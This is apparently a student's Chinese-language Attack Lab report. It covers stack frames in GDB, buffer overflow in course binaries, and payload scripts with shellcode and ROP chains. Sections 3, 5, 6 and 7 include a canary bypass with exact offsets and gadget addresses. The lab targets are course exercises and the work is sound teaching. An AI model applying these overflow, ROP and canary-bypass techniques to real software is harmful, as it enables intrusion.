# Lab 3 Attack Lab 实验报告

> 实验环境：Ubuntu 22.04.5 LTS（WSL2，x86-64）/ GDB 12.1 / glibc 2.35。

---

## 1. 观察栈帧 `input`

### 1.1 实机截图

在 `attack/` 目录中启动 `gdb ./dark-calc`，执行 `b input`、`r`，再单步执行 `sub rsp,0x10`，用 `info registers`、`bt`、`x/2gx $rbp` 观察栈帧：

![图 1-1 在 input 断点处观察 rbp/rsp、调用栈与返回地址](report_img/t1a.png)

在 `main` 的 `call input`（`0x401acc`）处下断点，用 `si` 逐条指令进入 `input`，观察 `call` 压栈与 prologue 三条指令对 `rsp`/`rbp` 的影响：

![图 1-2 从 call input 逐指令执行到 input prologue 结束](report_img/t1b.png)

在 `input` 的 `leave`（`0x4019d5`）处下断点，逐条执行 `leave`、`ret` 回到 `main`：

![图 1-3 从 leave 之前逐指令返回到调用者 main](report_img/t1c.png)

### 1.2 问题回答

**（1）`input` 函数是谁调用的？**

`main` 调用的。图 1-1 的 `bt` 显示 `#0 input`、`#1 0x401ad1 in main`。

**（2）`input` 的前三条指令在做什么？`$rbp` 指向的内存中的值来自哪里？**

```
0x401977: 55              push %rbp        # 保存调用者（main）的 rbp
0x401978: 48 89 e5        mov %rsp,%rbp    # 建立 input 自己的栈帧
0x40197b: 48 83 ec 10     sub $0x10,%rsp   # 为 16 字节局部缓冲区分配空间
```

`$rbp` 指向的单元里存的是 `main` 的 rbp（`0x721000800ff0`），它由 `input` 入口处的 `push %rbp` 写入（图 1-2 中 `x/1gx $rsp` 位于 `0x721000800fe0` 的值为 `0x721000800ff0`）；而 `main` 的 rbp 是 `main` 自己用 `mov %rsp,%rbp` 建立的，其保存的旧 rbp 来自更上层的调用者。

**（3）`$rbp + 8` 处存的值是什么？**

存的是 `input` 的返回地址 `0x0000000000401ad1`，即 `main` 中 `call input` 之后的下一条指令（`main+14`）。图 1-1 末尾 `x/2gx $rbp` 的第二列为 `0x0000000000401ad1`。对应的 `main` 反汇编为：

```
0x401acc <main+9>:  call 0x401977 <input>
0x401ad1 <main+14>: mov $0x0,%eax
```

**（4）是哪一行汇编代码在 `$rbp + 8` 处存入了值？**

是 `main` 中的 `call 0x401977 <input>`（地址 `0x401acc`）。图 1-2 中单步进入 `input` 后，`rsp = 0x721000800fe8`，`x/1gx $rsp` 显示该处正是 `0x401ad1`。

**（5）`call`、prologue、`leave`、`ret` 的作用**

| 指令 | 观察到的变化（图 1-2、图 1-3） | 作用 |
|---|---|---|
| `call` | 进入 `input` 前 `rsp=0x...0ff0`；进入后 `rsp=0x...0fe8`，`[rsp]=0x401ad1` | 把返回地址压栈并跳转到被调函数 |
| prologue `push rbp` | `rsp=0x...0fe0`，`[rsp]=0x721000800ff0` | 保存调用者的 rbp |
| prologue `mov rbp,rsp` | `rbp=rsp=0x...0fe0` | 建立当前函数的栈帧基址 |
| prologue `sub rsp,0x10` | `rsp=0x...0fd0` | 为局部变量分配空间 |
| `leave` | `rbp=0x...0ff0`，`rsp=0x...0fe8` | 等价于 `mov rsp,rbp; pop rbp`：释放局部空间并恢复调用者的 rbp |
| `ret` | `rip=0x401ad1`，`rsp=0x...0ff0` | 弹出返回地址到 `rip`，回到调用点继续执行 |

---

## 2. 用不同长度的字符串输入测试 `dark-calc`

### 2.1 20 与 32 个字符的实机现象

![图 2-1 分别输入 20 和 32 个 A 的运行结果](report_img/t2a.png)

20 个字符（`gets` 再写入 `\0`，共 21 字节）时程序没有崩溃，继续循环；表达式被截断为 15 个字符，`echo $((...))` 的结果为 `0`。输入结束后 `gets` 返回 NULL，程序打印 `42_is_The_Ànswer` 并正常退出。

32 个字符（共 33 字节）时程序发生段错误，shell 打印 `Segmentation fault (core dumped)`（退出码 139）。

### 2.2 GDB 观察超量数据的去向

在 `input` 调用 `gets` 之后（`0x40199f`）下断点，输入 32 个字符，观察栈帧：

![图 2-2 输入 33 字节后 gets 返回处的栈内容](report_img/t2b.png)

缓冲区起始于 `$rbp-0x10 = 0x721000800fd0`，布局为：

| 偏移 | 内容 | 说明 |
|---|---|---|
| 0–15 | 16 字节缓冲区 | `char expression[16]` |
| 16–23 | saved rbp | 被 0x41 覆盖 |
| 24–31 | 返回地址 | 被覆盖为 `0x4141414141414141` |
| 32 起 | `main` 的栈帧 | 继续向高地址写入 |

### 2.3 回答

**问题一：20、32 个字符时程序如何表现？报错是什么？**

- 20 字符（21 字节）时，多出的 5 字节只覆盖了 saved rbp，返回地址完好，程序不崩溃，继续循环并在 EOF 后正常退出。
- 32 字符（33 字节）时，返回地址被完全覆盖为 `0x4141414141414141`，`input` 的 `ret` 跳转到非法地址，发生 **段错误（Segmentation fault / SIGSEGV，退出码 139）**。

**问题二：超量数据被写到了哪里？**

从缓冲区起点 `0x721000800fd0` 开始向高地址连续写入：先填满 16 字节缓冲区，再依次覆盖 **saved rbp** 和 **返回地址**，继续写入还会进入 `main` 的栈帧（`0x721000800ff0` 之后）。图 2-2 中 `0x721000800fd0`–`0x721000800fe8` 均为 `0x4141414141414141`。

---

## 3. 利用缓冲区漏洞执行 `./malware`

### 3.1 攻击流程

1. `input` 的缓冲区为 16 字节，返回地址位于缓冲区起始偏移 **24** 处（16 字节缓冲区 + 8 字节 saved rbp）。
2. 让输入以字符串 `"./malware"` 开头并以 `\0` 结束。`input` 中的 `strcpy(command_buf, expression)` 会把 `"./malware"` 复制到全局 `command_buf`（地址 `0x6030d0`）。
3. 用填充字节补齐到偏移 24，再把返回地址改写为 `0x401a6b`——`eval` 中 `mov edi,0x6030d0; call system@plt` 两条指令的起点。
4. `input` 的 `ret` 直接跳到 `0x401a6b`，执行 `system("./malware")`；`malware` 由 `dark-calc` 派生，沿父进程链能找到 `dark-calc`，从而判定“炸弹”被引爆。

`payload.py` 的核心：

```python
payload  = b"./malware\x00"
payload += b"A" * (24 - len(payload))
payload += struct.pack("<Q", 0x401a6b)
```

payload 字节布局：

| 偏移 | 字节 | 含义 |
|---|---|---|
| 0–9 | `2e 2f 6d 61 6c 77 61 72 65 00` | `"./malware\0"`，被 `strcpy` 复制进 `command_buf` |
| 10–23 | `41` × 14 | 填充 |
| 24–31 | `6b 1a 40 00 00 00 00 00` | 返回地址 `0x401a6b` |

### 3.2 实机结果

![图 3-1 payload.py 引爆 malware 的运行结果](report_img/t3.png)

`pstree` 显示进程链为 `xterm → bash → dark-calc → sh -c ./malware → malware`，说明 `malware` 确实由 `dark-calc` 派生，脚本输出：

```
### The bomb was triggered by the dark-calc process. ###
### You have successfully detonated the bomb! Congratulations! ###
```

之后 `dark-calc` 因被伪造的 rbp 而崩溃（`Bus error (core dumped)`），但炸弹信息已经输出。

---

## 4. 用 GDB 检查 `main` 函数的机器码

### 4.1 实机截图

在 `input` 入口处断下后，用 `disas main` 列出 `main` 的汇编，并用 `x/12xb 0x401ac3` 查看机器码在内存中的存放：

![图 4-1 main 函数的前几条指令及其机器码](report_img/t4.png)

### 4.2 问题回答

**（1）前三行汇编对应的机器码**

| 汇编 | 机器码 |
|---|---|
| `push %rbp` | `55` |
| `mov %rsp,%rbp` | `48 89 e5` |
| `mov $0x0,%eax` | `b8 00 00 00 00` |

**（2）机器码在内存中的排列方式与各指令的内存区间**

机器码按指令顺序逐字节连续存放，多字节操作数按小端序排列（`mov $0x0,%eax` 的 32 位立即数为 `00 00 00 00`；`call` 的 32 位相对偏移也是小端）。`main` 第一条指令从 `0x401ac3` 开始：

```
地址        字节
0x401ac3    55                 push %rbp            （1 字节，0x401ac3）
0x401ac4    48 89 e5           mov %rsp,%rbp        （3 字节，0x401ac4–0x401ac6）
0x401ac7    b8 00 00 00 00     mov $0x0,%eax        （5 字节，0x401ac7–0x401acb）
0x401acc    e8 a6 fe ff ff     call input           （5 字节，0x401acc–0x401ad0）
```

三行指令对应的内存区间分别为 `0x401ac3`（1 B）、`0x401ac4–0x401ac6`（3 B）、`0x401ac7–0x401acb`（5 B），下一条指令从 `0x401acc` 开始。图 4-1 的 `x/12xb` 输出与之一致。

---

## 5. 栈空间执行

### 5.1 思路

`dark-calc` 的 `main` 运行在一块由 `mmap` 固定在 `0x721000000000` 附近的栈上（可读/写/执行），因此栈上地址是确定的。GDB 中观察到的布局：

| 位置 | 地址/偏移 | 内容 |
|---|---|---|
| 缓冲区 | `0x721000800fd0` | `input` 的 16 字节缓冲区 |
| saved rbp | `0x721000800fe0`（+0x10） | — |
| 返回地址 | `0x721000800fe8`（+0x18） | 被改写为 shellcode 地址 |
| shellcode | `0x721000800ff0`（+0x20） | 返回地址之后、guard page 之前 |

payload 把 `rip` 指向 `0x721000800ff0`，shellcode 只有 12 字节：

```
bf 04 00 00 00     mov $4,%edi          # grade_eval 的参数
b8 87 1a 40 00     mov $0x401a87,%eax   # grade_eval 的地址
ff d0              call *%rax
```

进入 shellcode 时 `rsp=0x721000800ff0`（16 字节对齐），`call` 压栈后 `grade_eval` 入口 `rsp % 16 == 8`，满足 System V ABI 对 `printf` 的对齐要求。

`payload_dark.py` 的核心：

```python
sc  = b"\xbf\x04\x00\x00\x00" + b"\xb8" + p32(0x401a87) + b"\xff\xd0"
payload = b"A" * 24 + p64(0x721000800ff0) + sc
```

### 5.2 实机结果

![图 5-1 payload_dark.py 调用 grade_eval(4) 的运行结果](report_img/t5.png)

成功把 `rip` 指向栈上的机器码并调用 `grade_eval(4)`，输出中包含 `Hope A will be your grade!`。

---

## 6. ROP

### 6.1 攻击思路

`dark-calc-nx` 是非 PIE 程序，栈不可执行且地址随机，但代码段地址固定，可用其中的 gadget 拼出调用链：

| 地址 | 内容 |
|---|---|
| `0x401a33` | `pop rdi; ret` |
| `0x401a34` | `ret` |
| `0x401978` | `grade_eval` |

`input` 的返回地址偏移同样是 24。ROP 链为：

```
24 字节填充
→ pop rdi; ret      （0x401a33）
→ 4                 （放入 rdi）
→ ret               （0x401a34，用于栈对齐）
→ grade_eval        （0x401978）
```

**为什么要多加一个 `ret`：** 进入第一个 gadget 时 `rsp % 16 == 0`，`pop rdi` 之后为 8，若直接 `ret` 到 `grade_eval`，其入口 `rsp % 16 == 0`，`printf` 内部的 `movaps` 等指令会因未对齐而崩溃。多执行一次 `ret` 后，`grade_eval` 入口 `rsp % 16 == 8`，符合 ABI。实测去掉这个 `ret` 时，程序确实崩溃在 `__vfprintf_internal`（`__printf` ← `grade_eval`）。

`payload_rop.py` 的核心：

```python
payload  = b"A" * 24
payload += p64(0x401a33) + p64(4) + p64(0x401a34) + p64(0x401978)
```

### 6.2 实机结果

![图 6-1 payload_rop.py 在 dark-calc-nx 上的运行结果](report_img/t6.png)

ROP 链成功调用 `grade_eval(4)`，输出中包含 `Hope A will be your grade!`。

---

## 7. Canary

### 7.1 攻击思路

`dark-log` 的 `input` 栈帧布局（源码与反汇编一致）：

| 成员 | 偏移 | 说明 |
|---|---|---|
| `expression[128]` | `rbp-0x120` | `gets` 的目标缓冲区 |
| `logMsg[128]` | `rbp-0xa0` | 复制目的地 |
| `len` | `rbp-0x20` | 复制偏移，初值 0 |
| canary | `rbp-0x8` | `fs:0x28` 的值 |

关键点：`len` 位于 `expression` 起始偏移 `0x100`（256）处，可以被 `gets` 的溢出改写；而 canary 位于偏移 `0x118`（280）处。程序随后执行：

```c
memcpy(f.logMsg + f.len, f.expression, sizeof(f.expression));
```

只要把 `len` 改成 `0xa0`，目的地址就变成 `logMsg + 0xa0 = rbp`，即 `memcpy` 会把 128 字节的受控数据写到 **saved rbp / 返回地址** 上；而输入总长控制在 260 字节（0x104），没有触及偏移 0x118 的 canary，校验照常通过。

payload 布局：

| 偏移 | 内容 |
|---|---|
| 0–7 | 伪造的 rbp（`0x42` × 8，即字符 `B`） |
| 8–15 | `pop rdi; ret`（`0x4018a3`） |
| 16–23 | 参数 `4` |
| 24–31 | `ret`（`0x4018a4`，对齐用） |
| 32–39 | `grade_eval`（`0x401677`） |
| 40–127 | 填充 |
| 128–255 | 填充（作为 `logMsg` 的源数据） |
| 256–259 | `len = 0xa0`（小端 `a0 00 00 00`） |

`payload_canary.py` 的核心：

```python
chain  = b"B" * 8 + p64(0x4018a3) + p64(4) + p64(0x4018a4) + p64(0x401677)
payload = chain.ljust(128, b"\x00") + b"C" * 128 + p32(0xa0)
```

### 7.2 实机验证

在 canary 校验处（`0x4017df`）观察：canary 槽位的值与 `fs:0x28` 相等，`[rbp+8]` 起已经是 ROP 链；继续执行 `leave`、`ret` 便会跳入 `pop rdi; ret`，最终输出见图 7-2。

![图 7-1 dark-log 中 canary 校验通过且返回地址已被改写](report_img/t7a.png)

![图 7-2 payload_canary.py 绕过 canary 后调用 grade_eval(4)](report_img/t7b.png)

canary 未被破坏，`memcpy` 把 ROP 链写到 `rbp` 之后，`leave/ret` 成功跳入 gadget 链，最终输出包含 `Hope A will be your grade!`。

### 7.3 思考：如何重新排列局部变量使攻击失效？

应把 `len` 放到 `expression` **之前**（更低地址），例如：

```c
struct log_frame {
  int  len;             // 放在缓冲区之前
  char expression[128];
  char logMsg[128];
  char pad[8];
};
```

这样 `gets` 对 `expression` 的越界写入只会沿高地址方向覆盖 `logMsg` 和 canary，永远到不了低地址的 `len`；`memcpy` 的目的地址就恒为 `logMsg`，不会落到 saved rbp/返回地址上，越界利用链被切断，canary 也能照常拦截对返回地址的覆盖。

也可以把 `len` 放到 canary **之后**：要改 `len` 必须先破坏 canary，`__stack_chk_fail` 会直接终止程序。

原因是栈溢出只能向高地址连续覆盖，而本漏洞的利用依赖“`len` 恰好位于可溢出区间内、且能被改写成更大的偏移”。现代编译器把数组放到低地址、标量放到高地址的栈布局，正是为了不让线性溢出精确命中这类控制变量；用结构体固定顺序反而重新制造了这种相邻关系。

> 实验由能工智人完成，报告由人工智能辅助完成。

